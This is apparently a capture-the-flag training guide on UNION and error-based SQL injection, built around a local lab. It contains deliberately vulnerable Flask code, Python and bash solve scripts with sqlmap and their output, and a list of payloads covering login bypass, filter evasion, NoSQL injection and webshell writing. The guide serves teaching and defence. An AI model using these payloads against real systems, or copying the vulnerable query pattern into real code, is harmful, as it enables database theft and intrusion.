# SQL Injection (In-Band / UNION / Error-Based)

> **Category:** Web · Injection · **Difficulty:** Beginner → Intermediate · **Lab demo:** `solves/s08_sqli.py` (verified ✔)
> **Related:** [09 Blind SQLi](../../challenge-types/blind-sql-injection/README.md) · [24 Auth bypass](../../challenge-types/authentication-bypass/README.md) · NoSQL notes in Advanced techniques
> **Practice first:** exercise W08 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** User input is concatenated into an SQL query, so characters like `'` end the intended string and let you write your own SQL. *In-band* means the results come back in the same response, either as rows (UNION) or in error messages (error-based).
- **Objective:** Bypass a login, or read other tables (users, secrets, flags).
- **Concepts tested:** SQL syntax, string contexts, comments, `UNION SELECT` column matching, database metadata tables.
- **Why organisers use it:** It's the canonical injection bug and tests careful, incremental reasoning.
- **Difficulty:** Beginner (login bypass) to Intermediate (UNION with filters, different DBMS).

## Recognition
- **Descriptions:** "Search our products", "Login portal", "Our database is very secure", "Bobby Tables", "Little Bobby".
- **Title clues:** *SQL*, *query*, *table*, *select*, *union*, *Bobby*, *injection*, *database*.
- **Inputs to test:** search boxes, `?id=`, `?sort=`, `?category=`, login forms, JSON fields, cookies, and headers stored in logs (`User-Agent`).
- **Confirming output:** a single `'` produces a 500 error or a DB error message (`unrecognized token`, `You have an error in your SQL syntax`, `unterminated quoted string`). `''` (two quotes) works normally again. That pair is the strongest early signal.
- **Different from [09](../../challenge-types/blind-sql-injection/README.md):** here you **see** query output or errors; blind gives you only true/false or timing.
- **Different from NoSQL injection:** NoSQL uses JSON operators (`{"$ne": null}`), not quotes (see Advanced techniques).

## Prerequisites
- **Essential**
  - String context: `WHERE name = '<input>'` → input `x' OR '1'='1` → `WHERE name = 'x' OR '1'='1'`.
  - Numeric context: `WHERE id = <input>` → `1 OR 1=1` (no quotes needed).
  - Comments end the rest of the query: `-- -` (MySQL needs a space after `--`, so the trailing `-` keeps it), `#` (MySQL), `/* */`.
  - **UNION SELECT** appends rows. It requires **the same number of columns** and compatible types.
- **Helpful**
  - Metadata tables: SQLite `sqlite_master`; MySQL/Postgres/MSSQL `information_schema.tables`/`columns`; Oracle `all_tables`.
  - Concatenation: `||` (SQLite, Postgres, Oracle), `CONCAT()` (MySQL), `+` (MSSQL); `group_concat()` / `string_agg()` to squeeze many rows into one.
- **Advanced**
  - Error-based extraction (MySQL `extractvalue()`, Postgres `CAST(x AS int)`), stacked queries (`; DROP …`), second-order injection (stored, executed later), WAF bypasses (`/**/`, case, encodings).

**DBMS fingerprint cheatsheet**

| Test | SQLite | MySQL | PostgreSQL | MSSQL |
|---|---|---|---|---|
| version | `sqlite_version()` | `@@version` | `version()` | `@@version` |
| string concat | `'a'\|\|'b'` | `CONCAT('a','b')` | `'a'\|\|'b'` | `'a'+'b'` |
| tables | `sqlite_master` | `information_schema.tables` | `information_schema.tables` | `information_schema.tables` |
| comment | `--` | `-- -`, `#` | `--` | `--` |

## Tools
| Tool | Use | Command | Mistake |
|---|---|---|---|
| Burp Repeater | Manual, step-by-step | edit `q=` and resend | URL-encoding: `#` must be `%23` in URLs |
| curl `-G --data-urlencode` | Correct encoding | `curl -G --data-urlencode "q=x' UNION SELECT 1,2,3-- -" URL` | Raw spaces/`#` in URL break it |
| `response_analyzer.py` | Quick differential (status/len/ERR:SQL) | `python3 response_analyzer.py "URL?q=FUZZ" -p wid -p "wid'" -p "wid''"` | — |
| sqlmap | Automate once confirmed | `sqlmap -u 'URL?q=wid' -p q --batch --dump` | Running it before understanding; noisy and often banned |

### Scripts and automation
- **`web/response_analyzer.py`**: confirms injection quickly by marking `ERR:SQL`, `STATUS` and `LEN` differences:
  `python3 response_analyzer.py "http://t/sqli/products?q=FUZZ" -p wid -p "wid'" -p "wid' -- -"` (tested against this lab: flags `ERR:SQL` and the status change on `wid'`).
- **UNION column counter** (drop-in):
  ```python
  for n in range(1, 15):
      r = requests.get(URL, params={"q": f"x' UNION SELECT {','.join(['NULL']*n)}-- -"})
      if r.status_code == 200: print("columns:", n); break
  ```
- **sqlmap** once you understand it: `sqlmap -u "http://t/sqli/products?q=wid" -p q --dbms=sqlite --batch -T secrets --dump`.

## Solving workflow
1. **Baseline.** Send a normal value and note status, length and content. *Expect:* normal results.
2. **Break it.** Send `'` (and `"`). *Expect:* 500 or an error mentioning SQL. *Interpret:* input reaches a quoted string context. Then send `''`: *Expect:* normal again, which confirms injection rather than generic input validation.
3. **Determine context and a working comment.** Try `wid'-- -` (should behave like `wid`). For numeric parameters: `1-- -`, `2-1`.
4. **Count columns.** `x' UNION SELECT NULL-- -`, then `NULL,NULL`, and so on until no error (or use `ORDER BY 1`, `ORDER BY 2`, … until it errors: the last good number is the count).
5. **Find which columns are displayed.** `x' UNION SELECT 'a','b','c'-- -` and look for where `a`, `b` and `c` appear.
6. **Fingerprint the DBMS** using the table above, by placing version functions in a displayed column.
7. **Enumerate tables, then columns.** SQLite: `SELECT name,sql FROM sqlite_master`. Others: `information_schema.tables`/`columns`.
8. **Dump the target table.** Use `group_concat()` if only one row is displayed.
9. **If there are no errors and no output:** go to [09 Blind SQLi](../../challenge-types/blind-sql-injection/README.md).

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Search our widget catalogue. The search uses our very own query builder."* Target: `http://localhost:5000/sqli/products?q=`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/injection.py:sqli_products -->
_Vulnerable code: `challenges/web/scripts/lab/routes/injection.py`_

```python
@bp.get("/sqli/products")
def sqli_products():
    q = request.args.get("q", "")
    sql = f"SELECT id, name, price FROM products WHERE name LIKE '%{q}%'"
    try:
        rows = db().execute(sql).fetchall()
    except sqlite3.Error as e:
        return {"error": str(e), "query": sql}, 500      # verbose error = recon gift
    return {"results": [list(r) for r in rows]}
```
<!-- END lab-source routes/injection.py:sqli_products -->

**Solve script:**
<!-- BEGIN demo-code s08 -->
_File: `challenges/web/scripts/lab/solves/s08_sqli.py`_

```python
"""08 SQL injection (UNION-based) against a SQLite search endpoint."""
import requests
from common import BASE, step, show, find_flag, done

URL = f"{BASE}/sqli/products"


def q(payload):
    r = requests.get(URL, params={"q": payload})
    return r.status_code, r.json()


step("Baseline: normal search")
show("q=wid", q("wid"))

step("Single quote breaks the query -> injectable, and the error leaks the SQL")
show("q='", q("'"))

step("Find column count: UNION SELECT with 1,2,3... until no error")
for n in range(1, 6):
    cols = ",".join(["NULL"] * n)
    code, body = q(f"zzz' UNION SELECT {cols}-- -")
    print(f"    {n} column(s) -> {code}")
    if code == 200:
        break

step("Enumerate tables (SQLite keeps them in sqlite_master)")
code, body = q("zzz' UNION SELECT 1,name,sql FROM sqlite_master WHERE type='table'-- -")
for row in body["results"]:
    show("table", row)

step("Dump the secrets table")
code, body = q("zzz' UNION SELECT id,flag,NULL FROM secrets-- -")
show("rows", body)
done(find_flag(str(body)))
```
<!-- END demo-code s08 -->

**Actual output:**
<!-- BEGIN demo-output s08 -->
```text
$ python3 solves/s08_sqli.py
[*] Baseline: normal search
    q=wid: (200, {'results': [[1, 'widget', 9.99]]})
[*] Single quote breaks the query -> injectable, and the error leaks the SQL
    q=': (500, {'error': 'unrecognized token: "\'"', 'query': "SELECT id, name, price FROM products WHERE name LIKE '%'%'"})
[*] Find column count: UNION SELECT with 1,2,3... until no error
    1 column(s) -> 500
    2 column(s) -> 500
    3 column(s) -> 200
[*] Enumerate tables (SQLite keeps them in sqlite_master)
    table: [1, 'products', 'CREATE TABLE products(id INTEGER, name TEXT, price REAL)']
    table: [1, 'secrets', 'CREATE TABLE secrets(id INTEGER, flag TEXT)']
    table: [1, 'users', 'CREATE TABLE users(id INTEGER, username TEXT, password TEXT)']
    table: [1, 'vault', 'CREATE TABLE vault(id INTEGER, secret TEXT)']
[*] Dump the secrets table
    rows: {'results': [[1, 'FLAG{union_select_all_the_things}', None]]}
[+] FLAG: FLAG{union_select_all_the_things}
```
<!-- END demo-output s08 -->

**Interpretation:**
- `'` → 500 with `unrecognized token` and the **full query** echoed: a SQLite string context inside `LIKE '%…%'`.
- Column count: 1 and 2 errored, **3 worked**, which matches `id, name, price`.
- `sqlite_master` revealed four tables. `secrets(id, flag)` is the obvious target, so `UNION SELECT id,flag,NULL FROM secrets` put the flag into the results array.

**Why it works:** The query is built with an f-string. The `'` closes the LIKE string, `UNION SELECT` appends attacker-chosen rows, and `-- -` comments out the trailing `%'`. A parameterised query (`... LIKE ?`, with `f"%{q}%"` as a bound value) would make the input pure data.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s08 -->
_File: `challenges/web/scripts/lab/solves/s08_sqli.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 08 UNION SQL injection from a Kali terminal: confirm by hand with curl, then let sqlmap dump the table.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/sqli/products
curl -s -G $U --data-urlencode "q='" | head -c 200; echo
curl -s -G $U --data-urlencode "q=zzz' UNION SELECT 1,name,sql FROM sqlite_master WHERE type='table'-- -" | jq -c '.results[]' | head -3
sqlmap -u "$U?q=x" -p q --batch --dbms=sqlite --dump -T secrets --flush-session --output-dir /tmp/wk/sqlmap --disable-coloring 2>&1 \
  | grep -E 'Type:|Payload:|FLAG' | tee /tmp/wk/w08
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w08 | head -1)"
```
<!-- END demo-kali s08 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s08 -->
```text
$ bash solves/s08_sqli.sh
{"error":"unrecognized token: \"'\"","query":"SELECT id, name, price FROM products WHERE name LIKE '%'%'"}

[1,"products","CREATE TABLE products(id INTEGER, name TEXT, price REAL)"]
[1,"secrets","CREATE TABLE secrets(id INTEGER, flag TEXT)"]
[1,"users","CREATE TABLE users(id INTEGER, username TEXT, password TEXT)"]
    Type: UNION query
    Payload: q=x' UNION ALL SELECT NULL,CHAR(113,122,122,118,113)||CHAR(109,76,82,72,98,69,83,69,107,75,107,117,113,116,90,88,106,65,74,68,98,68,115,100,65,83,80,118,121,67,120,100,73,98,89,106,119,65,97,106)||CHAR(113,98,118,106,113),NULL-- weTD
| 1  | FLAG{union_select_all_the_things} |
[+] FLAG: FLAG{union_select_all_the_things}
```
<!-- END demo-kali-output s08 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Comment syntax:** MySQL needs `-- ` with a trailing space; in URLs that space becomes `+` or `%20`, so use `-- -`. `#` must be URL-encoded as `%23`.
- **Column count wrong:** UNION errors look like generic errors. Change one variable at a time.
- **Type mismatch:** Postgres/MSSQL reject `'a'` in an integer column, so use `NULL` until types are known.
- **LIMIT 1 on the original query:** your UNION row may be second. Make the original return nothing (`x'` with a nonsense prefix) or use `LIMIT 1 OFFSET 1`.
- **Filters:** spaces stripped → `/**/`; `UNION` blocked → `UnIoN`, `UNI/**/ON`; quotes blocked in numeric context → `CHAR()`/hex literals.
- **Dead end:** `'` and `''` behave identically to normal input, and so do numeric tricks. Probably parameterised. Check other parameters, headers and cookies, then move on.

### Advanced techniques and variations
- **Login bypass:** `admin'-- -` as username; `' OR 1=1-- -`; when a password hash is compared in code, use UNION to supply your own row (`' UNION SELECT 1,'admin','<md5 of known pw>'-- -`).
- **Error-based (MySQL):** `' AND extractvalue(1,concat(0x7e,(SELECT flag FROM flags)))-- -`.
- **Out-of-band:** MySQL `LOAD_FILE`/`INTO OUTFILE` (write a webshell if FILE privilege and a writable web root), MSSQL `xp_dirtree` DNS exfil.
- **Second-order:** register as `admin'-- -`, then trigger a page that reuses your stored username in a query.
- **NoSQL (MongoDB) injection:** JSON `{"username":"admin","password":{"$ne":null}}`; regex extraction `{"$regex":"^F"}`. Express parses `password[$ne]=x` in forms into an operator object. (The team solved CNCC-2026 *IndigoNotes* with NoSQLi + mass assignment; see the [challenge index](../../../../KNOWLEDGE_INDEX.md#challenge-archive).)

## Quick reference
| | |
|---|---|
| **Recognise** | `'` → 500/DB error and `''` → normal; search/login/id parameters |
| **First 3 actions** | `'` vs `''` · `-- -` comment works? · `ORDER BY n` / `UNION SELECT NULL…` column count |
| **Tools** | Burp Repeater, curl `--data-urlencode`, response_analyzer.py, sqlmap |
| **Key payloads** | `' OR 1=1-- -` · `x' UNION SELECT 1,2,3-- -` · `UNION SELECT name,sql,NULL FROM sqlite_master` · `UNION SELECT table_name,NULL FROM information_schema.tables` |
| **Next steps** | no output → [09](../../challenge-types/blind-sql-injection/README.md) · creds found → login · FILE priv → webshell |
| **Pitfalls** | comment syntax/encoding, column count, types, LIMIT 1 hiding your row |
